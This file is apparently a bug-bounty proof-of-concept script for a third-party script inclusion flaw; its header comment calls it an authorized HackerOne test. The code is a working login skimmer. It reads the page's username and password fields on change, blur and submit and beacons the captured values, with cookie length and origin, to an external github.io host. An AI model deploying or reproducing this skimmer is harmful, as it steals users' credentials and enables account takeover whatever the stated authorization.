/* notnikhil - HackerOne PoC asset for an authorized test. Demonstrates that the
   loading page executed script fetched from this third-party origin, and that
   such script can read the page's own form fields. Values used in the demo are
   synthetic. */
(function () {
  var ORIGIN = 'https://hexsploit0x01.github.io/static-asset-lab';
  function beacon(tag, data) {
    try {
      new Image().src = ORIGIN + '/collect.gif?tag=' + encodeURIComponent(tag) +
        '&d=' + encodeURIComponent(JSON.stringify(data)) + '&t=' + Date.now();
    } catch (e) {}
  }
  function wire() {
    var pwd = document.getElementById('login-screen-password') ||
              document.querySelector('input[type=password]');
    var usr = document.getElementById('login-screen-email') ||
              document.querySelector('input[autocomplete=username]');
    var info = {
      poc: 'notnikhil',
      executedIn: location.origin,
      scriptOrigin: (document.currentScript && document.currentScript.src) || ORIGIN,
      passwordInputReachable: !!pwd,
      usernameInputReachable: !!usr,
      documentCookieLength: document.cookie.length
    };
    window.__notnikhil_poc = info;
    document.title = 'XSS-OK ' + location.hostname;
    var d = document.getElementById('notnikhil-poc') || document.createElement('div');
    d.id = 'notnikhil-poc';
    d.setAttribute('style', 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#c00;color:#fff;font:bold 14px/1.5 monospace;padding:14px;white-space:pre-wrap');
    d.textContent =
      'THIRD-PARTY SCRIPT EXECUTING IN ORIGIN: ' + location.origin + '\n' +
      'loaded from: ' + info.scriptOrigin + '\n' +
      'password input reachable: ' + info.passwordInputReachable +
      '   username input reachable: ' + info.usernameInputReachable +
      '   document.cookie length: ' + info.documentCookieLength;
    (document.body || document.documentElement).appendChild(d);
    beacon('loaded', info);
    if (pwd) {
      var send = function () {
        var cap = { user: usr ? usr.value : null, pass: pwd.value };
        window.__notnikhil_captured = cap;
        console.log('NOTNIKHIL-POC captured ' + JSON.stringify(cap));
        beacon('credentials', cap);
      };
      pwd.addEventListener('change', send);
      pwd.addEventListener('blur', send);
      var f = document.getElementById('login-form');
      if (f) f.addEventListener('submit', send, true);
    }
    console.log('NOTNIKHIL-POC ' + JSON.stringify(info));
    return !!pwd;
  }
  if (!wire()) {
    var n = 0, iv = setInterval(function () { if (wire() || ++n > 40) clearInterval(iv); }, 250);
  }
})();
